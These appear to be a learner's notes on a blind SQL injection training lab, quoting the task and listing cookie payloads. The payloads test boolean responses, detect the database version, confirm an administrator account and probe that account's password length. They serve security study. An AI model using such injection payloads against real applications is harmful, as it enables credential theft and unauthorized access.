- Blind SQL injection with conditional responses
- Blind SQL injection with conditional errors

> ### QUESTION:  
> This lab contains a blind SQL injection vulnerability. The application uses a `tracking cookie` for analytics, and performs a SQL query containing the value of the submitted cookie.
>
> The results of the SQL query are not returned, and no error messages are displayed. But the application includes a `Welcome back message` in the page `if the query returns any rows`.
>
> The database contains a different table called users, with columns called username and password. You need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.
>
> To solve the lab, log in as the administrator user.

> ### UNDERSTANDING:
> - No welcome back when first logging in website 

> - Test if the sql can be hampered with ( ' )

> - Find the tracking cookie, 
> - if any row is returned, the webpage sends welcome back. Test if its true
> - `TrackingId= 12321' and 1=1--`, `TrackingId= 12321' and 1=2--`

> - cookie / http cookie: a data stored on users computer while they are browsing the web
> - cookies can have many functions



> - Check response validity
> - `TrackingId=1234' and 1=1--`

> - See the type of database it's using
> - `TrackingId=12321' and SUBSTRING(VERSION(),1,1)='8' `
>   - PostgreSQL 16.4
>   - 8.0.40 (mysql)
>   - Oracle Database 19c Enterprise Edition Release 19.0.0.0.0

> - `' and (select username from users where username='administrator') = 'administrator' --`
> - `' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')=20-- `